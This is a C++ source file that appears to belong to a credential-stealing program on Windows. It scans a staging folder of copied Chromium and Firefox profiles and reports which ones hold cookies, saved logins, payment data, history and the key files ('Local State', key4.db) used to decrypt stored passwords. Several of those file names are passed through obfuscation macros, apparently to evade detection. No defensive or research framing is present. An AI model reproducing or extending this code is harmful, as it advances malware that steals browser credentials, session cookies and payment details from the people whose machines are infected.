#include "browser_inventory.h"
#include "file_utils.h"

#include <string>
#include <vector>

namespace {

std::vector<std::wstring> directories(const std::wstring& root) {
    std::vector<std::wstring> result;
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(root, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return result;
    do {
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0 ||
            !(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }
        result.push_back(data.cFileName);
    } while (FindNextFileW(find, &data));
    FindClose(find);
    return result;
}

std::wstring display_name(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'_') ch = L' ';
    }
    return value;
}

std::string artifact_flag(const std::wstring& profile,
                          const std::wstring& relative) {
    return file_exists(join_path(profile, relative)) ? "1" : "0";
}

}  // namespace

BrowserInventoryStats write_browser_inventory(
    const std::wstring& source_dir,
    const std::wstring& out_dir) {
    BrowserInventoryStats stats;
    std::string report = "BROWSER_INVENTORY\r\n\r\nChromium family:\r\n";
    const std::wstring raw_root =
        join_path(join_path(source_dir, L"browser"), L"raw");

    for (const std::wstring& browser : directories(raw_root)) {
        ++stats.chromium_browsers;
        const std::wstring browser_root = join_path(raw_root, browser);
        for (const std::wstring& profile_name : directories(browser_root)) {
            const std::wstring profile =
                join_path(browser_root, profile_name);
            ++stats.chromium_profiles;
            report += "  " +
                narrow_utf8(display_name(browser) + L"/" +
                            display_name(profile_name)) +
                XOBF(" cookies=")+
                artifact_flag(profile, XOBFW(L"Network\\Cookies")) +
                " logins=" + artifact_flag(profile, XOBFW(L"Login Data")) +
                " payments=" + artifact_flag(profile, XOBFW(L"Web Data")) +
                " history=" + artifact_flag(profile, L"History") +
                " local_state=" +
                artifact_flag(profile, XOBFW(L"Local State")) + "\r\n";
        }
    }

    report += "\r\nFirefox family:\r\n";
    WIN32_FIND_DATAW data = {};
    HANDLE find =
        FindFirstFileW(join_path(source_dir, L"FF_*").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (!(data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
                (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
                continue;
            }
            const std::wstring profile_name = data.cFileName;
            const std::wstring profile =
                join_path(source_dir, profile_name);
            ++stats.firefox_profiles;
            report += "  " + narrow_utf8(profile_name.substr(3)) +
                XOBF(" cookies=")+
                artifact_flag(profile, XOBFW(L"cookies.sqlite")) +
                " logins=" +
                artifact_flag(profile, L"logins.json") +
                " history=" +
                artifact_flag(profile, L"places.sqlite") +
                " keys=" + artifact_flag(profile, L"key4.db") + "\r\n";
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }

    report += "\r\nTotals:\r\n";
    report += "  chromium_browsers=" +
        std::to_string(stats.chromium_browsers) + "\r\n";
    report += "  chromium_profiles=" +
        std::to_string(stats.chromium_profiles) + "\r\n";
    report += "  firefox_profiles=" +
        std::to_string(stats.firefox_profiles) + "\r\n";

    ensure_directory(join_path(out_dir, L"browser"));
    write_utf8_file(join_path(join_path(out_dir, L"browser"),
                             L"inventory.txt"),
                    report);
    return stats;
}
